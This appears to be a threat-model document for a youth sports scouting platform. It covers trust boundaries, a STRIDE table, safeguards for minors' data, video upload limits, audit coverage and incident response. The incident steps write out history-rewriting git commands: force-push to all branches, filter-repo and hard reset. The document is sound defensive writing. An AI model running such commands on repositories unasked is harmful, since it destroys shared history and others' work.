        DB[("PostgreSQL (:5432, Core Tables, JSONB, AuditLog)")]
        ML["ML Jobs (ml/, Detectors, Forecasts)"]
        OLLAMA["Ollama LLM (:11434, qwen2.5:7b / qwen2.5:3b)"]
    end

    USER -->|"HTTPS / HTTP + HttpOnly Cookie"| WEB
    WEB -->|"API Requests + Cookie + Origin Header"| API
    USER -->|"CSV / Spreadsheet Text"| WEB

    FETCH -->|"HTTPS + FOOTYSTATS_API_KEY (Boundary: pipeline -> external FootyStats API)"| FS_API
    FS_API -->|"Real Player & Match JSON"| FETCH
    FETCH -->|"Writes raw JSON"| CACHE
    CACHE -->|"Reads cached JSON"| LOAD
    LOAD -->|"Validated Rows (SQLAlchemy)"| DB
    SYNTH -->|"Synthetic Seed Rows"| DB

    API -->|"Parameterized SQL + AuditLog Inserts"| DB
    DB -->|"Filtered Facts / Profile Data"| API
    API -->|"Fact Sheet / Question Text (No External Network)"| OLLAMA
    OLLAMA -->|"Summary / Parsed Query Form"| API
    DB -->|"Read Features"| ML
    ML -->|"Write Flags & Forecasts"| DB
```

Key trust boundaries:
- **User Browser -> Next.js / FastAPI**: Untrusted input (login credentials, CSV text, search queries, form payloads). Validated by Pydantic, sport modules, and RBAC checks in `apps/api`.
- **Pipeline -> External FootyStats API**: `data/pipelines/footystats/fetch.py` sends `FOOTYSTATS_API_KEY` over HTTPS to `api.football-data-api.com` (via `data/pipelines/footystats/client.py`, which redacts the key from errors) and stores real player JSON in a local cache folder outside the Git repository (`check_outside_repo` refuses any path inside the repo). `load.py` reads that cache and writes validated rows to PostgreSQL.
- **FastAPI -> Ollama**: Player data stays on the local machine. The API sends only already-filtered profile facts to Ollama and validates the response before returning it.

## STRIDE analysis per component

| Component | Threat (STRIDE) | Risk in NorthStar | Current Mitigation | Open Gap |
| --- | --- | --- | --- | --- |
| **Next.js Web (`apps/web`)** | **S / I** (XSS stealing tokens or rendering injected text) | Stolen session or script execution in browser | Session token is in an `HttpOnly` cookie, not `localStorage`; LLM summaries are rendered as plain text, not HTML | No Content-Security-Policy header configured yet |
| **FastAPI API (`apps/api`)** | **S / T / E** (CSRF, forged JWT, privilege escalation) | Cross-site writes or role bypass | `SameSite=Lax` cookie plus `Origin` check (`check_origin`), HS256 JWT with pinned algorithm, DB re-check of active user and role on every request | No login rate limiting; no early JWT revocation before the 8 hour expiry |
| **FastAPI API (`apps/api`)** | **D** (Expensive hashing or oversized uploads) | CPU exhaustion on login or CSV import | Password length capped at 1024 chars; CSV import capped at 1,000,000 chars and 500 players | No per-IP or per-account request throttling |
| **PostgreSQL (`db`)** | **T / R** (Tampering with `audit_log` or `flag_event`) | An insider or attacker alters or deletes history | Application code only appends to `audit_log` and `flag_event` | No PostgreSQL trigger or restricted DB role blocks `UPDATE` / `DELETE` yet |
| **Data Pipelines (`data/pipelines`)** | **I / T** (Key leak, real player data committed, bad import data) | Paid `FOOTYSTATS_API_KEY` exposed or real player records pushed to public Git | `client.py` redacts the key; `fetch.py` refuses cache paths inside the repo; `.gitignore` blocks common data files; `load.py` validates against sport modules | Relies on developer discipline not to force-add files or paste real data into tests |
| **Ollama LLM (`ollama`)** | **I / T** (Hallucinated stats or leaking hidden flags) | Summary invents numbers about a child or reveals withheld flags | Fact sheet is built after role/consent checks; `summary.py` withholds replies with ungrounded numbers, flag names, or word comparisons | Real numbers attached to the wrong metric name can still pass the pattern check |

## Minors' privacy safeguards

Youth data often describes children under 18 (`Player.is_minor` derived from `date_of_birth`). The platform enforces privacy across consent, visibility, and analytics:

1. **Consent at sign-up (`apps/api/app/services/writes.py`)**: Creating a minor via `POST /players` or bulk import requires a signed consent form with a named guardian (`guardian_name`). Three open-ended rows are created in `consent`: `data_storage`, `analytics`, and `scouting_visibility`.
2. **Consent withdrawal (`POST /players/{id}/consent/withdraw`)**: A coach, admin, or the player can withdraw `analytics` or `scouting_visibility` (naming the guardian for a minor). Nothing is deleted: active granted rows get `valid_until` set to yesterday, a new `granted = false` row starts today, and `consent.withdraw` is written to `audit_log`.
3. **Visibility and non-disclosure (`apps/api/app/services/access.py`, `apps/api/app/routers/players.py`)**:
   - A scout cannot open a minor's profile unless `scouting_visibility` consent is in effect. Refused requests return **404** (not 403) so the caller cannot confirm the minor exists.
   - In `POST /search`, minors without `scouting_visibility` consent come back as redacted `withheld` cards without identifying fields.
   - In table tennis match rows (`opponent_details` in `apps/api/app/services/views.py`), `may_view` decides whether the opponent's name and profile link are shown or the row says `"a registered player"`, and players viewing their own record see no opponent names.
   - A scout case (`apps/api/app/services/cases.py`) is read by the caller's own organisation and only while `may_view` allows the player. Paths name the player, never the case, so there is no case id to guess.
   - A player named on match video (`apps/api/app/services/video.py`): only a coach of that player's academy can put the name on or take it off. A caller who may not open the player's file is told somebody is named, and not who. A clip a coach uploaded belongs to their academy, and for a coach of another one it does not exist (404). Outside footage loaded by hand belongs to nobody and is open to every coach.
4. **Analytics exclusion (`apps/api/app/services/cohort.py`, `apps/api/app/services/concept_filter.py`, `apps/api/app/services/views.py`, `apps/api/app/services/rating.py`, `apps/api/app/services/flags.py`, `apps/api/app/routers/players.py`, tested in `apps/api/tests/test_analytics_consent.py`)**: Withdrawing `analytics` consent removes the minor's readings from cohort percentiles (`cohort.py` and `views.py`) and search statistics (`concept_filter.py`), hides talent flags (`overlooked`, `breakout` in `flags.py`) while keeping integrity flags (`fraud`, `duplicate`, `anomaly`), excludes their matches from ratings (`rating.py`), and blocks the LLM profile summary (`players.py`).
5. **Known retention and erasure gap**: Withdrawing `data_storage` is currently rejected because full record erasure is not implemented yet.

## Match video uploads

A coach can put a large file on the server (`PUT /video/uploads/{id}/file`). What stands in the way
of abuse, in `apps/api/app/services/video_upload.py`, tested in `apps/api/tests/test_video_upload.py`:

- Only a coach with an academy may upload, and only that academy's coaches see, replace or remove it.
- The size is announced first and capped (`VIDEO_MAX_MB`, 4 GB). More bytes than announced stop the
  transfer, fewer are refused, and a file that is not whole is deleted.
- At most five videos on their way per academy, at most 20 kept only for clips, and an upload must leave `VIDEO_KEEP_FREE_MB` free.
- The file is named by the server, kept outside the repository, played back only to the academy's own coaches
  (`GET /video/uploads/{id}/file`, always as `video/mp4` with `nosniff`), and never opened by the API, which only checks that it starts like an MP4 or MOV.
- The NUL guard skips this one body, because video is full of zero bytes and the guard would hold
  gigabytes in memory. The path and query are still checked.

Known gaps:
- **The worker decodes a file somebody else made**, with OpenCV's bundled FFmpeg, as the user who
  started it. A crafted video that exploits FFmpeg would run as that user. Run the worker in a
  container without network access before accepting videos from people we do not know.
- Reading a moment (`GET /video/{id}/moment`, `/freeze`, `/movement`, `/space`) is open to the same people as the clip,
  and stores nothing. Tested in `apps/api/tests/test_video.py`.
- Saved moments (`/video/{id}/marks`) are seen by their author and the author's organisation, and changed only by the
  author; anyone else gets a 404. The browser sends the marks and the server works out the reading, so a verdict or
  an xG cannot be forged. They name tracks, not people. One organisation can keep 500 on a clip.
- Clips of an opponent (`/opponents`, decision 0022) are seen, added and removed by the academy's own coaches only;
  a clip or a video of another academy answers 404. Tested in `apps/api/tests/test_opponent_clips.py`.
- A clip's video is played back (`GET /video/{id}/file`) to exactly the people who may open the clip,
  with the same check. The file name comes from the clip's own row, cleaned of anything but letters,
  digits and dashes, never from the request.
- Videos are not encrypted on disk and are kept until a coach removes them.
- A coach whose connection breaks, or an API that stops half way, can leave an upload that never
  arrives. It holds one of the five places until it is removed.

## Audit coverage and integrity guarantees

### Current audit log coverage

| Action in `audit_log` | Service / Router | Tested in |
| --- | --- | --- |
| `auth.login`, `auth.login_failed`, `auth.logout` | `apps/api/app/routers/auth.py` | `apps/api/tests/test_auth.py` |
| `player.create`, `consent.grant`, `measurement.create` | `apps/api/app/services/writes.py` | `apps/api/tests/test_writes.py` |
| `consent.withdraw` | `apps/api/app/services/writes.py` | `apps/api/tests/test_consent_withdrawal.py` |
| `players.import` | `apps/api/app/services/imports.py` | `apps/api/tests/test_import.py` |
| `results.import` | `apps/api/app/services/results_import.py` | `apps/api/tests/test_results_import.py` |
| `match_event.create`, `match_event.delete`, `match_event.details` | `apps/api/app/services/events.py` | `apps/api/tests/test_events.py`, `apps/api/tests/test_event_analysis.py` |
| `flag.dismissed`, `flag.confirmed`, `flag.needs_info` | `apps/api/app/services/flags.py` | `apps/api/tests/test_flags.py`, `apps/api/tests/test_audit_coverage.py` |
| `case.open`, `case.report`, `case.decision` | `apps/api/app/services/cases.py` | `apps/api/tests/test_cases.py` |
| `release.decision` | `apps/api/app/services/release.py` | `apps/api/tests/test_release.py` |
| `video.name`, `video.unname` | `apps/api/app/services/video.py` | `apps/api/tests/test_video.py` |
| `video.upload`, `video.remove` | `apps/api/app/services/video_upload.py` | `apps/api/tests/test_video_upload.py` |
| `player.merge`, `player.unmerge` | `apps/api/app/services/merge.py` | `apps/api/tests/test_merge.py` |
| `submission.create`, `submission.approve`, `submission.update`, `submission.consent`, `submission.reject`, `submission.needs_info`, `organization.create` | `apps/api/app/services/submissions.py` | `apps/api/tests/test_submissions.py`, `apps/api/tests/test_audit_coverage.py` |

### Documented audit findings (missing or not yet built)

- **Player profile updates**: There is currently no player edit or update endpoint or service function in `apps/api/app/services/writes.py` or `apps/api/app/routers/players.py`. When player editing is added, it must write an `audit_log` entry (for example `player.update`) with before/after metadata.
- **Read access to minors' profiles**: `GET /players/{player_id}/profile` and `GET /players/{player_id}/summary` in `apps/api/app/routers/players.py` do not write an audit row when a minor's record is viewed.
- **Search and assistant queries**: `POST /search` (`apps/api/app/routers/search.py`) and `POST /assistant` (`apps/api/app/routers/assistant.py`) do not log `search.run` events yet.
- **Shortlist mutations**: `PUT /shortlist/{player_id}` writes `case.open` when it opens a case. The private note, and `DELETE /shortlist/{player_id}`, write no `audit_log` row.

### Append-only integrity guarantees

By design (`apps/api/app/models/audit_log.py` and `docs/schema.md`), `audit_log` has no `updated_at` column and no application code path that updates or deletes rows. However, append-only behavior is currently enforced by **application convention only**. There is no PostgreSQL `BEFORE UPDATE OR DELETE` trigger or restricted database role (`REVOKE UPDATE, DELETE ON audit_log`) yet; adding that database-level enforcement remains an open `TODO`.

## Incident response notes

### 1. Leaked `FOOTYSTATS_API_KEY` or `JWT_SECRET`
1. **Rotate immediately**: Generate a new `FOOTYSTATS_API_KEY` from the FootyStats dashboard (this key costs money and public repos are scraped within minutes) or generate a new `JWT_SECRET` (`python -c "import secrets; print(secrets.token_urlsafe(48))"`).
2. **Deploy the new secret**: Update the `.env` or environment variables on the running API/pipeline host and restart the API. Rotating `JWT_SECRET` invalidates all active session cookies immediately.
3. **Remove from Git if committed**: If the secret was committed, do not rely on a follow-up commit deleting it. Rewrite history with `git filter-repo` (or BFG), force-push, and notify teammates to re-clone.
4. **Check for abuse**: Review FootyStats API quota usage and `audit_log` for unexpected logins or imports during the exposure window.

### 2. Real player record accidentally committed to Git
Because this repository is public, Git history is permanent once pushed and cloned.
1. **Stop and notify**: Alert the team lead and security owner immediately. Do not push additional commits on top of it.
2. **Purge from Git history**: Remove the file or commit from all branches and tags using `git filter-repo --invert-paths --path <file>` and force-push (`git push --force --all` and `--tags`), or delete and recreate the public branch/repo if needed.
3. **Coordinate local clones**: Every teammate must re-clone or hard-reset (`git fetch --all && git reset --hard origin/main`) so the purged history is not re-introduced.
4. **Assess minor impact**: If the committed data contained a minor's identity or biometrics, document the incident, affected fields, and exposure window for guardian/federation notification.

### 3. Compromised or misused account
1. **Disable the account immediately**: Set `User.is_active = false` in PostgreSQL. Because `apps/api/app/deps.py` re-checks the database on every request, active JWT sessions for that account stop working on the very next request.
2. **Preserve evidence**: Query `audit_log` by `actor_user_id`, `ip_address`, and `created_at` to see every login, import, consent change, flag decision, or merge the account performed.
3. **Contain bad changes**: Undo any unauthorized duplicate merges (`apps/api/app/services/merge.py`, `unmerge` uses the `player.merge` audit row) and review any `PlayerSubmission` or `Flag` decisions made by the account.
4. **Restore safely**: Reset the account's password to a fresh strong secret (re-hashed as argon2id) or issue a new account before setting `is_active = true`.

